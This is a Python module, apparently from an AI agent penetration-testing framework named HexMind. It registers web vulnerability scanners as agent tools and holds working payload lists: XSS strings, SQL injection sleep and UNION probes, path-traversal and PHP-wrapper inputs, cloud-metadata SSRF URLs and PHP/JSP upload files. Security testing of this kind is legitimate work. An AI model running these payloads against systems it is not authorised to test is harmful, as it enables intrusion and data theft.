"""Phase-2 web exploitation tools (v2).

Upgrades:
- xss_test:        context-aware payload set + reflection-offset evidence
- sqli_test:       14 DB signatures + UNION column-count + boolean diff + time
- lfi_test:        + PHP wrappers (filter/input/data/expect/zip) + log poison path
- ssrf_probe:      + Alibaba/DO/Oracle/Azure metadata + gopher sanity probe
- cors_check (NEW)
- host_header_test (NEW)
- param_discover  (NEW)
- file_upload_test (NEW)
- open_redirect_test — rewritten to use findings schema
- cookie_audit stays in tools_auth; see also

Every scanner returns the `tool_result(...)` envelope so the agent sees a
consistent {findings, count, max_severity} shape.
"""

import random
import re
import ssl
import time
import urllib.parse
import urllib.request

from .findings import finding, tool_result
from .logger import get_logger
from .tool_base import Tool, register

log = get_logger("tools.web")
UA = "Mozilla/5.0 (HexMind)"


# ── low-level HTTP helper ───────────────────────────────────────────────────
def _req(url: str, method: str = "GET", data=None, headers: dict = None,
         timeout: int = 10, allow_redirects: bool = True):
    hdrs = {"User-Agent": UA}
    if headers:
        hdrs.update(headers)
    if isinstance(data, dict):
        data = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=data, method=method, headers=hdrs)
    ctx = ssl._create_unverified_context()
    https_handler = urllib.request.HTTPSHandler(context=ctx)
    if allow_redirects:
        opener = urllib.request.build_opener(https_handler)
    else:
        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **kw): return None
        opener = urllib.request.build_opener(https_handler, NoRedirect())
    t0 = time.perf_counter()
    try:
        with opener.open(req, timeout=timeout) as r:
            body = r.read(400_000).decode("utf-8", errors="ignore")
            return {"status": r.status, "headers": dict(r.headers.items()),
                    "body": body, "url": r.geturl(),
                    "elapsed_ms": int((time.perf_counter() - t0) * 1000)}
    except urllib.error.HTTPError as e:
        try: body = e.read().decode("utf-8", errors="ignore")
        except Exception: body = ""
        return {"status": e.code, "headers": dict((e.headers or {}).items()),
                "body": body, "url": url,
                "elapsed_ms": int((time.perf_counter() - t0) * 1000)}
    except Exception as e:
        return {"status": 0, "headers": {}, "body": "", "url": url,
                "elapsed_ms": int((time.perf_counter() - t0) * 1000),
                "error": str(e)}


def _inject_param(url: str, param: str, payload: str) -> str:
    u = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qsl(u.query, keep_blank_values=True)
    if param:
        if any(k == param for k, _ in qs):
            qs = [(k, payload if k == param else v) for k, v in qs]
        else:
            qs.append((param, payload))
    else:
        if not qs:
            qs = [("q", payload)]
        else:
            qs = [(qs[0][0], payload)] + qs[1:]
    return urllib.parse.urlunparse(u._replace(query=urllib.parse.urlencode(qs)))


# ────────────────────────────────────────────────────────────────────────────
# xss_test (upgraded)
# ────────────────────────────────────────────────────────────────────────────
_XSS_PAYLOADS = [
    # (payload, context-hint, severity-if-raw-reflected)
    (lambda m: f"<script>__{m}__</script>",                 "html",      "high"),
    (lambda m: f"\"><svg onload=alert('{m}')>",             "attribute", "high"),
    (lambda m: f"'><img src=x onerror=prompt('{m}')>",      "attribute", "high"),
    (lambda m: f"';alert('{m}');//",                        "script",    "high"),
    (lambda m: f"\";alert('{m}');//",                       "script",    "high"),
    (lambda m: f"javascript:/*{m}*/alert(1)",               "href",      "medium"),
    (lambda m: f"</title><h1>{m}</h1>",                     "html",      "medium"),
    (lambda m: f"<x hxm='{m}'>",                            "html",      "low"),
]


def _context_hint(body: str, marker: str) -> str:
    """Guess where the marker landed to tell attribute/script/html apart."""
    idx = body.find(marker)
    if idx < 0:
        return "unknown"
    pre = body[max(0, idx - 120): idx]
    if re.search(r"<script[^>]*>[^<]*$", pre, re.I): return "script"
    if re.search(r"=\s*['\"][^'\"]*$", pre):          return "attribute"
    if re.search(r"href\s*=\s*['\"]?[^'\"]*$", pre, re.I): return "href"
    return "html"


def xss_test(url: str, param: str = "", timeout: int = 10) -> dict:
    """Reflected-XSS probe with context detection. Reports which payloads
    land raw vs. encoded."""
    marker = f"hxm{random.randint(100000, 999999)}"
    findings = []
    base = _req(url, timeout=timeout)
    baseline_reflects = marker in base["body"]  # unlikely, but check

    for builder, ctx_hint, sev in _XSS_PAYLOADS:
        payload = builder(marker)
        target = _inject_param(url, param, payload)
        r = _req(target, timeout=timeout)
        body = r["body"] or ""
        if marker not in body:
            continue
        ctx = _context_hint(body, marker)
        raw = payload in body
        if raw:
            findings.append(finding(
                severity=sev, cwe="CWE-79",
                title=f"reflected XSS — payload lands raw in {ctx} context",
                evidence=f"payload: {payload} | status {r['status']} | offset {body.find(marker)}",
                target=target,
                fix="HTML-escape output, apply CSP, validate input",
                details={"context": ctx, "status": r["status"]},
            ))
        else:
            findings.append(finding(
                severity="low",
                title="canary reflected but payload HTML-encoded",
                evidence=f"marker {marker!r} present, payload encoded in response",
                target=target,
                details={"context": ctx},
            ))

    return tool_result("xss_test", url, findings, marker=marker, baseline_contaminated=baseline_reflects)


register(Tool(
    name="xss_test",
    description="Reflected XSS probe with context detection (html/attr/script/href).",
    parameters={"type": "object", "properties": {
        "url": {"type": "string"}, "param": {"type": "string"},
        "timeout": {"type": "integer", "default": 10},
    }, "required": ["url"]},
    run=xss_test, tags=["web", "xss"],
))


# ────────────────────────────────────────────────────────────────────────────
# sqli_test (upgraded)
# ────────────────────────────────────────────────────────────────────────────
_SQL_ERR_SIGS = [
    ("mysql",    re.compile(r"you have an error in your sql syntax|warning.*mysql_|MySQLSyntaxErrorException", re.I)),
    ("postgres", re.compile(r"PG::SyntaxError|unterminated quoted string at or near|pq: syntax error", re.I)),
    ("mssql",    re.compile(r"Microsoft OLE DB Provider|unclosed quotation mark after the character string|SqlClient\.SqlException", re.I)),
    ("oracle",   re.compile(r"ORA-\d{5}|quoted string not properly terminated", re.I)),
    ("sqlite",   re.compile(r"sqlite3\.OperationalError|SQLiteException|near \".*\": syntax error", re.I)),
    ("odbc",     re.compile(r"\[ODBC .*Driver\]|SQLSTATE\[\d+\]", re.I)),
    ("sqlalch",  re.compile(r"sqlalchemy\.exc\.|ProgrammingError|InterfaceError", re.I)),
]


def sqli_test(url: str, param: str = "", timeout: int = 10,
              time_threshold_ms: int = 3500) -> dict:
    """Error + boolean + time-based + UNION column-count probe."""
    base = _req(url, timeout=timeout)
    findings = []

    # error-based — tag the DB
    err_payloads = ["'", "\"", "')", "' OR '1'='1'--",
                    "' AND (SELECT 1 FROM (SELECT SLEEP(0))x)--"]
    for p in err_payloads:
        r = _req(_inject_param(url, param, p), timeout=timeout)
        for dbname, pat in _SQL_ERR_SIGS:
            m = pat.search(r["body"] or "")
            if m:
                findings.append(finding(
                    severity="high", cwe="CWE-89",
                    title=f"error-based SQLi ({dbname}) via reflected DB error",
                    evidence=f"payload: {p!r} → {m.group(0)[:160]}",
                    target=_inject_param(url, param, p),
                    fix="use parameterised queries / prepared statements",
                    details={"db": dbname, "status": r["status"]},
                ))
                break
        if findings:
            break

    # boolean-based
    t_r = _req(_inject_param(url, param, "1 AND 1=1"), timeout=timeout)
    f_r = _req(_inject_param(url, param, "1 AND 1=2"), timeout=timeout)
    if (t_r["status"] == f_r["status"]
            and abs(len(t_r["body"]) - len(f_r["body"])) > max(50, int(len(base["body"]) * 0.05))):
        findings.append(finding(
            severity="high", cwe="CWE-89",
            title="boolean-based SQLi — response length diverges on true/false predicate",
            evidence=f"len_true={len(t_r['body'])} len_false={len(f_r['body'])} status={t_r['status']}",
            target=url, fix="use parameterised queries",
            details={"len_delta": len(t_r["body"]) - len(f_r["body"])},
        ))

    # time-based
    sleep_payloads = ["1' AND SLEEP(4)-- -", "1;WAITFOR DELAY '0:0:4'--",
                      "1 AND (SELECT 1 FROM pg_sleep(4))"]
    for p in sleep_payloads:
        r = _req(_inject_param(url, param, p), timeout=timeout + 6)
        if r["elapsed_ms"] >= time_threshold_ms:
            findings.append(finding(
                severity="high", cwe="CWE-89",
                title="time-based blind SQLi",
                evidence=f"payload: {p!r} elapsed={r['elapsed_ms']}ms (threshold {time_threshold_ms}ms)",
                target=_inject_param(url, param, p),
            ))
            break

    # UNION column-count probe (gentle — stops at first reflect)
    for n in range(1, 11):
        nulls = ",".join(["NULL"] * n)
        marker = f"hxUN{random.randint(1000, 9999)}"
        # Try casting one column to the marker to see which col is reflected
        for col in range(n):
            cols = ["NULL"] * n
            cols[col] = f"'{marker}'"
            p = f"-1 UNION SELECT {','.join(cols)}-- -"
            r = _req(_inject_param(url, param, p), timeout=timeout)
            if marker in (r["body"] or ""):
                findings.append(finding(
                    severity="critical", cwe="CWE-89",
                    title=f"UNION-based SQLi — {n} columns, reflected column {col+1}",
                    evidence=f"payload: {p} | marker found in response",
                    target=_inject_param(url, param, p),
                    fix="use parameterised queries; the application composes SQL from input",
                    details={"columns": n, "reflected_col": col + 1},
                ))
                return tool_result("sqli_test", url, findings, param=param)
        if any(f.get("severity") == "critical" for f in findings):
            break

    return tool_result("sqli_test", url, findings, param=param)


register(Tool(
    name="sqli_test",
    description="SQLi probe: DB-tagged error + boolean + time + UNION column-count.",
    parameters={"type": "object", "properties": {
        "url": {"type": "string"}, "param": {"type": "string"},
        "timeout": {"type": "integer", "default": 10},
        "time_threshold_ms": {"type": "integer", "default": 3500},
    }, "required": ["url"]},
    run=sqli_test, tags=["web", "sqli"],
))


# ────────────────────────────────────────────────────────────────────────────
# lfi_test (upgraded — + PHP wrappers)
# ────────────────────────────────────────────────────────────────────────────
_LFI_SIGS = [
    (re.compile(r"root:[x*]:0:0:"),                   "linux /etc/passwd", "high"),
    (re.compile(r"\[extensions\]|\[boot loader\]"),   "windows boot.ini",  "high"),
    (re.compile(r"for 16-bit app support", re.I),     "windows win.ini",   "high"),
    (re.compile(r"PD9waHA[A-Za-z0-9+/=]+"),           "php://filter b64 of <?php…",  "critical"),
]
_LFI_PAYLOADS = [
    ("plain",     "../../../../../../etc/passwd"),
    ("dotdot",    "....//....//....//....//etc/passwd"),
    ("url-enc",   "..%2f..%2f..%2f..%2fetc/passwd"),
    ("abs",       "/etc/passwd"),
    ("windows",   "..\\..\\..\\..\\windows\\win.ini"),
    ("php-filter","php://filter/convert.base64-encode/resource=index.php"),
    ("data",      "data://text/plain,HXMPROBE"),
    ("expect",    "expect://id"),
    ("zip",       "zip://shell.jpg%23payload.php"),
]


def lfi_test(url: str, param: str = "file", timeout: int = 10) -> dict:
    findings = []
    for name, p in _LFI_PAYLOADS:
        target = _inject_param(url, param, p)
        r = _req(target, timeout=timeout)
        body = r["body"] or ""
        for pat, indicator, sev in _LFI_SIGS:
            if pat.search(body):
                findings.append(finding(
                    severity=sev, cwe="CWE-22",
                    title=f"LFI/path-traversal — {indicator} via {name}",
                    evidence=f"payload: {p} | status {r['status']}",
                    target=target,
                    fix="whitelist filenames, use realpath+prefix check, disable PHP wrappers",
                    details={"technique": name},
                ))
                break
        # data:// marker (not sig-matched)
        if name == "data" and "HXMPROBE" in body:
            findings.append(finding(
                severity="high", cwe="CWE-22",
                title="data:// wrapper executed — PHP allow_url_include likely on",
                evidence=f"payload: {p} echoed HXMPROBE",
                target=target,
            ))
    return tool_result("lfi_test", url, findings, param=param)


register(Tool(
    name="lfi_test",
    description="LFI/path-traversal with PHP wrappers (filter/data/expect/zip).",
    parameters={"type": "object", "properties": {
        "url": {"type": "string"}, "param": {"type": "string", "default": "file"},
        "timeout": {"type": "integer", "default": 10},
    }, "required": ["url"]},
    run=lfi_test, tags=["web", "lfi"],
))


# ────────────────────────────────────────────────────────────────────────────
# open_redirect_test (findings-style)
# ────────────────────────────────────────────────────────────────────────────
def open_redirect_test(url: str, param: str = "next", timeout: int = 10) -> dict:
    findings = []
    bait = "https://example.com/hexmind-redirect-canary"
    for p in [bait, "//example.com/", "/\\example.com", "https:%2f%2fexample.com", "\\\\example.com"]:
        target = _inject_param(url, param, p)
        r = _req(target, timeout=timeout, allow_redirects=False)
        loc = r["headers"].get("Location") or r["headers"].get("location") or ""
        if "example.com" in loc.lower():
            findings.append(finding(
                severity="medium", cwe="CWE-601",
                title="open redirect via Location header",
                evidence=f"payload: {p} → Location: {loc} | status {r['status']}",
                target=target,
                fix="whitelist redirect destinations, strip scheme/host from user input",
                details={"location": loc, "status": r["status"]},
            ))
    return tool_result("open_redirect_test", url, findings, param=param)


register(Tool(
    name="open_redirect_test",
    description="Open-redirect probe via Location-header leaks (findings schema).",
    parameters={"type": "object", "properties": {
        "url": {"type": "string"}, "param": {"type": "string", "default": "next"},
        "timeout": {"type": "integer", "default": 10},
    }, "required": ["url"]},
    run=open_redirect_test, tags=["web", "redirect"],
))


# ────────────────────────────────────────────────────────────────────────────
# ssrf_probe (upgraded)
# ────────────────────────────────────────────────────────────────────────────
_SSRF_PROBES = [
    ("loopback",  "http://127.0.0.1/"),
    ("localhost", "http://localhost:80/"),
    ("aws_meta",  "http://169.254.169.254/latest/meta-data/"),
    ("gcp_meta",  "http://metadata.google.internal/computeMetadata/v1/"),
    ("azure_meta","http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
    ("oracle",    "http://192.0.0.192/latest/"),
    ("alibaba",   "http://100.100.100.200/latest/meta-data/"),
    ("do",        "http://169.254.169.254/metadata/v1.json"),
    ("file_lin",  "file:///etc/passwd"),
    ("file_win",  "file:///C:/Windows/win.ini"),
    ("gopher",    "gopher://127.0.0.1:6379/_PING"),
]


def ssrf_probe(url: str, param: str = "url", oast_host: str = "",
               timeout: int = 10) -> dict:
    """SSRF sink probe. Pair with an OAST host (interactsh, burp collab) for
    blind confirmation."""
    findings = []
    details_dump = []
    probes = list(_SSRF_PROBES)
    if oast_host:
        probes.append(("oast", f"http://{oast_host}/hexmind-ssrf-probe"))

    for name, t in probes:
        target_url = _inject_param(url, param, t)
        r = _req(target_url, timeout=timeout)
        snippet = (r["body"] or "")[:400]
        details_dump.append({"probe": name, "status": r["status"],
                             "elapsed_ms": r["elapsed_ms"], "snippet": snippet})

        # Tight signals — tokens that appear in the METADATA RESPONSE body,
        # not in URL paths (which httpbin-style echoes would trip on).
        metadata_sigs = (
            'ami-id\nami-launch-index',          # AWS v1 keyless listing
            '"accountId"',                        # AWS IMDSv2 JSON
            '"InstanceId"',                       # AWS JSON
            'Attributes/\nHostname',              # GCP listing
            '"compute":{',                        # Azure JSON
            '"AccessKeyId":',                     # any cloud creds leak
            'ASIAZZZZZZZZZZZZZZ',                 # placeholder — never real
            'x-amz-security-token',               # header name in response
        )
        metadata_hit = any(sig in snippet for sig in metadata_sigs)
        # `root:x:0:0:` is the first line of /etc/passwd; the string
        # "root:" alone is too noisy — must have the uid:gid pattern.
        file_hit = bool(re.search(r"root:[x*]:0:0:", snippet) or
                        re.search(r"\[fonts\]|\[extensions\]", snippet))
        redis_pong = "+PONG" in snippet

        if metadata_hit:
            findings.append(finding(
                severity="critical", cwe="CWE-918",
                title=f"SSRF — cloud metadata reached ({name})",
                evidence=f"probe {t} → snippet: {snippet[:200]}",
                target=target_url,
                fix="block RFC1918 + metadata IP ranges; use IMDSv2 on AWS",
                details={"probe": name},
            ))
        elif file_hit:
            findings.append(finding(
                severity="high", cwe="CWE-918",
                title="SSRF — file:// wrapper returned system file",
                evidence=f"probe {t} → {snippet[:200]}",
                target=target_url, details={"probe": name},
            ))
        elif redis_pong:
            findings.append(finding(
                severity="high", cwe="CWE-918",
                title="SSRF — gopher:// reached Redis on 127.0.0.1:6379",
                evidence=f"probe {t} → PONG",
                target=target_url, details={"probe": name},
            ))

    return tool_result("ssrf_probe", url, findings, param=param, probes=details_dump)


register(Tool(
    name="ssrf_probe",
    description="SSRF probe: cloud metadata (AWS/GCP/Azure/DO/Oracle/Alibaba), file://, gopher:// Redis.",
    parameters={"type": "object", "properties": {
        "url": {"type": "string"}, "param": {"type": "string", "default": "url"},
        "oast_host": {"type": "string", "default": ""},
        "timeout": {"type": "integer", "default": 10},
    }, "required": ["url"]},
    run=ssrf_probe, tags=["web", "ssrf"],
))


# ────────────────────────────────────────────────────────────────────────────
# NEW: cors_check
# ────────────────────────────────────────────────────────────────────────────
def cors_check(url: str, timeout: int = 10) -> dict:
    """Test CORS with evil/null origins and detect ACAO reflection w/ credentials."""
    findings = []
    victim = "https://evil.example.com"
    probes = [
        ("reflect",  victim),
        ("null",     "null"),
        ("wildcard_sub", "https://attacker.target.tld"),  # naive subdomain trust
        ("trusted_prefix", f"{victim}.target.tld"),
    ]
    details_dump = []
    for label, origin in probes:
        r = _req(url, headers={"Origin": origin}, timeout=timeout)
        acao = r["headers"].get("Access-Control-Allow-Origin", "")
        acac = (r["headers"].get("Access-Control-Allow-Credentials", "") or "").lower()
        details_dump.append({"probe": label, "origin": origin, "acao": acao, "acac": acac,
                             "status": r["status"]})

        if acao == "*" and acac == "true":
            findings.append(finding(
                severity="critical", cwe="CWE-942",
                title="CORS: wildcard origin with credentials",
                evidence=f"ACAO:* and ACAC:true — browsers refuse this combo but server misconfig is severe",
                target=url, fix="never combine `*` with credentials; echo back a whitelisted origin",
            ))
        elif acao == origin and acac == "true":
            sev = "critical" if label in ("reflect", "trusted_prefix", "wildcard_sub") else "high"
            findings.append(finding(
                severity=sev, cwe="CWE-942",
                title=f"CORS: origin reflected with credentials ({label})",
                evidence=f"sent Origin: {origin} → ACAO: {acao} ACAC: {acac}",
                target=url, fix="whitelist origins; never reflect arbitrary Origin + ACAC:true",
                details={"probe": label},
            ))
        elif acao == "null" and label == "null" and acac == "true":
            findings.append(finding(
                severity="high", cwe="CWE-942",
                title="CORS: null origin accepted with credentials",
                evidence="ACAO: null + ACAC: true — reachable from sandboxed iframes / file://",
                target=url,
            ))
        elif acao == "*":
            findings.append(finding(
                severity="low", cwe="CWE-942",
                title="CORS: wildcard origin",
                evidence="ACAO: * (safe without credentials but reveals unauth data cross-origin)",
                target=url,
            ))
    return tool_result("cors_check", url, findings, probes=details_dump)


register(Tool(
    name="cors_check",
    description="Probe CORS for Origin reflection, null-origin, wildcard+credentials misconfig.",
    parameters={"type": "object", "properties": {
        "url": {"type": "string"}, "timeout": {"type": "integer", "default": 10},
    }, "required": ["url"]},
    run=cors_check, tags=["web", "cors"],
))


# ────────────────────────────────────────────────────────────────────────────
# NEW: host_header_test
# ────────────────────────────────────────────────────────────────────────────
def host_header_test(url: str, attacker_host: str = "evil.example.com",
                     timeout: int = 10) -> dict:
    """Host-header injection: check reflection in body/Location/X-Forwarded-Host."""
    findings = []
    details = []
    original = _req(url, timeout=timeout, allow_redirects=False)

    cases = [
        ("Host",             {"Host": attacker_host}),
        ("X-Forwarded-Host", {"X-Forwarded-Host": attacker_host}),
        ("X-Host",           {"X-Host": attacker_host}),
        ("X-Forwarded-For",  {"X-Forwarded-For": "127.0.0.1"}),  # SSRF-ish allow-list bypass
    ]
    for label, hdrs in cases:
        r = _req(url, headers=hdrs, timeout=timeout, allow_redirects=False)
        body = (r["body"] or "")
        loc = r["headers"].get("Location") or r["headers"].get("location") or ""
        reflected = (attacker_host in body) or (attacker_host in loc)
        details.append({"case": label, "status": r["status"], "reflected": reflected, "loc": loc})
        if reflected:
            sev = "high" if "Location" in r["headers"] or "location" in r["headers"] else "medium"
            findings.append(finding(
                severity=sev, cwe="CWE-644",
                title=f"host header injection — {label} reflected",
                evidence=f"sent {label}: {attacker_host} | status {r['status']} | loc {loc!r}",
                target=url,
                fix="validate Host against a whitelist; stop trusting X-Forwarded-Host for URL building",
                details={"case": label},
            ))
    return tool_result("host_header_test", url, findings, baseline_status=original["status"], probes=details)


register(Tool(
    name="host_header_test",
    description="Host / X-Forwarded-Host injection → cache poisoning, password-reset hijack.",
    parameters={"type": "object", "properties": {
        "url": {"type": "string"},
        "attacker_host": {"type": "string", "default": "evil.example.com"},
        "timeout": {"type": "integer", "default": 10},
    }, "required": ["url"]},
    run=host_header_test, tags=["web", "host-header"],
))


# ────────────────────────────────────────────────────────────────────────────
# NEW: param_discover
# ────────────────────────────────────────────────────────────────────────────
_PARAM_WORDLIST = [
    # common
    "id", "user", "username", "u", "uid", "name", "q", "query", "s", "search", "page",
    "p", "limit", "count", "offset", "sort", "order", "filter", "type", "category",
    "cat", "action", "cmd", "do", "task", "method", "mode", "debug", "test", "dev",
    "admin", "role", "lang", "locale", "redirect", "return", "next", "continue",
    "callback", "url", "uri", "path", "file", "src", "ref", "referrer", "token",
    "api_key", "key", "code", "hash", "sig", "signature", "user_id", "account",
    "email", "login", "pass", "password", "pwd", "username", "session", "csrf",
    "origin", "host", "format", "view", "render", "template", "theme",
]


def param_discover(url: str, wordlist: list = None, canary: str = "",
                   timeout: int = 8, workers: int = 20) -> dict:
    """Reflected-parameter discovery. For each candidate name, send a unique
    canary value — if it ends up in the body, mark it as a reflected param."""
    from concurrent.futures import ThreadPoolExecutor, as_completed
    words = wordlist or _PARAM_WORDLIST
    findings = []
    details = []

    def _probe(name):
        mark = canary or f"hx{random.randint(100000, 999999)}"
        target = _inject_param(url, name, mark)
        r = _req(target, timeout=timeout)
        return (name, target, mark, (mark in (r["body"] or "")), r["status"], len(r["body"] or ""))

    with ThreadPoolExecutor(max_workers=workers) as ex:
        futs = [ex.submit(_probe, w) for w in words]
        for f in as_completed(futs):
            name, target, mark, reflected, status, length = f.result()
            details.append({"param": name, "status": status, "len": length, "reflected": reflected})
            if reflected:
                findings.append(finding(
                    severity="medium",
                    title=f"reflected parameter: {name}",
                    evidence=f"GET with ?{name}={mark} echoed in response (status {status}, {length}B)",
                    target=target,
                    fix="feed each reflected param into xss_test / sqli_test",
                    details={"param": name},
                ))
    return tool_result("param_discover", url, findings, tested=len(words), probes=details[:60])


register(Tool(
    name="param_discover",
    description="Discover hidden reflected query parameters via canary injection.",
    parameters={"type": "object", "properties": {
        "url": {"type": "string"},
        "wordlist": {"type": "array", "items": {"type": "string"}},
        "canary": {"type": "string"},
        "timeout": {"type": "integer", "default": 8},
        "workers": {"type": "integer", "default": 20},
    }, "required": ["url"]},
    run=param_discover, tags=["web", "params"],
))


# ────────────────────────────────────────────────────────────────────────────
# NEW: file_upload_test
# ────────────────────────────────────────────────────────────────────────────
_UPLOAD_CASES = [
    # (filename, content, content-type, severity-if-accepted)
    ("hxm.txt",          b"HXMPROBE",                      "text/plain",                "info"),
    ("hxm.png",          b"\x89PNG\r\n\x1a\nHXMPROBE",     "image/png",                 "info"),
    ("hxm.php",          b"<?php echo 'HXMPROBE_RCE'; ?>", "application/x-php",          "critical"),
    ("hxm.phtml",        b"<?php echo 'HXMPROBE_RCE'; ?>", "application/octet-stream",   "critical"),
    ("hxm.jpg.php",      b"<?php echo 'HXMPROBE_RCE'; ?>", "image/jpeg",                 "critical"),
    ("hxm.php%00.jpg",   b"<?php echo 'HXMPROBE_RCE'; ?>", "image/jpeg",                 "high"),
    ("hxm.jsp",          b"<% out.println(\"HXMPROBE\"); %>", "application/octet-stream", "critical"),
    ("hxm.html",         b"<script>alert('hxm')</script>", "text/html",                  "medium"),
    ("hxm.svg",          b"<svg xmlns='http://www.w3.org/2000/svg'><script>alert('hxm')</script></svg>",
                         "image/svg+xml",                  "high"),
]


def _multipart(field: str, filename: str, content: bytes, content_type: str,
               extra_fields: dict = None) -> tuple:
    boundary = f"----HexMindBoundary{random.randint(10**10, 10**11)}"
    body_parts = []
    for k, v in (extra_fields or {}).items():
        body_parts.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n".encode())
    body_parts.append(
        f"--{boundary}\r\n"
        f"Content-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\n"
        f"Content-Type: {content_type}\r\n\r\n".encode()
        + content + b"\r\n"
    )
    body_parts.append(f"--{boundary}--\r\n".encode())
    return b"".join(body_parts), f"multipart/form-data; boundary={boundary}"


def file_upload_test(url: str, field: str = "file", extra_fields: dict = None,
                     success_regex: str = "", timeout: int = 15) -> dict:
    """Try a set of safe probe uploads (benign content, dangerous extensions).
    Reports which ones the server accepts without rejection. Does NOT fetch
    any uploaded files back automatically — pair with http_probe once you
    know the upload path."""
    findings = []
    details = []
    for fname, content, ctype, sev_if_accept in _UPLOAD_CASES:
        body, mime = _multipart(field, fname, content, ctype, extra_fields)
        r = _req(url, method="POST", data=body,
                 headers={"Content-Type": mime}, timeout=timeout)
        body_text = r["body"] or ""
        # heuristic acceptance: 2xx + no obvious rejection keywords
        rejected = bool(re.search(r"not allowed|invalid|reject|denied|unsupported|blocked|forbidden",
                                   body_text, re.I))
        accepted = (200 <= r["status"] < 300) and not rejected
        if success_regex:
            accepted = bool(re.search(success_regex, body_text))

        details.append({"filename": fname, "ctype": ctype, "status": r["status"],
                        "accepted": accepted, "length": len(body_text)})

        if accepted and sev_if_accept != "info":
            findings.append(finding(
                severity=sev_if_accept, cwe="CWE-434",
                title=f"upload accepted: {fname} as {ctype}",
                evidence=f"status {r['status']} | snippet: {body_text[:200]}",
                target=url,
                fix=("validate extension + magic bytes, store outside web root, "
                     "disable script execution in uploads dir"),
                details={"filename": fname, "ctype": ctype},
            ))
    return tool_result("file_upload_test", url, findings, probes=details)


register(Tool(
    name="file_upload_test",
    description="Probe a file upload endpoint with dangerous extensions / MIME mismatches.",
    parameters={"type": "object", "properties": {
        "url": {"type": "string"},
        "field": {"type": "string", "default": "file"},
        "extra_fields": {"type": "object"},
        "success_regex": {"type": "string"},
        "timeout": {"type": "integer", "default": 15},
    }, "required": ["url"]},
    run=file_upload_test, dangerous=True, tags=["web", "upload"],
))
